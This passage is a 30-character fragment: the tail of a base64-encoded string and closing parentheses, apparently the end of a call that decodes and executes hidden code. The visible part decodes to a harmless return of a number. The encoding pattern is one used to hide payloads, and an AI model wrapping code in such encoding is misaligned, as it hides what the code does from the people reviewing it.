UpO3JldHVybiA1NjMxfSkoKQ=='))
